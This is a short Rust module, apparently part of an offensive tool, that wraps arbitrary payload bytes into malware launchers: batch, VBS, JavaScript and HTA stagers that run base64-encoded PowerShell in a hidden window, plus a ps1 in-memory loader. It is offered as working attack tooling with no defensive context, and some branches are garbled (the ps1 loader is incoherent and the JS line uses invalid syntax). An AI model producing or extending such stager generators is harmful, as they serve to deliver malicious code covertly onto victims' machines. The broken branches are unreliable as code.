use pyo3::prelude::*;

pub fn wrap(data: Vec<u8>, format: &str) -> PyResult<String> {
    let base64 = base64::encode(&data);
    
    match format {
        "bat" => Ok(format!("powershell -nop -w hidden -enc {}", base64)),
        "vbs" => Ok(format!("Dim x:x=WScript.CreateObject(\"WScript.Shell\"):x.run \"powershell -nop -w hidden -enc {}\"", base64)),
        "ps1" => Ok(format!("[byte[]]$p=0x{};Add-Member -in $p -t NoteProperty -n Execute -v (Add-Member -in ([AppDomain]::CurrentDomain.GetAssemblies()|Where-Object $_.ManifestModule -eq $null) -t NoteProperty -n Load -v (Add-Member -in (0|Select-Object -Property Name=Load -ExpandProperty Name -PassThru) -t NoteProperty -n Invoke -v $p) -PassThru).Load -PassThru -ErrorAction SilentlyContinue", 
            data.iter().map(|b| format!("{:02x}", b)).collect::<String>())),
        "js" => Ok(format!("var a=new ActiveXObject(\"WScript.Shell\"):a.Run(\"powershell -nop -w hidden -enc {}\",0,true)", base64)),
        "hta" => Ok(format!("<html><script>var p=new ActiveXObject(\"WScript.Shell\");p.Run(\"powershell -nop -w hidden -enc {}\");WScript.Quit();</script></html>", base64)),
        _ => Ok("Unknown".to_string())
    }
}
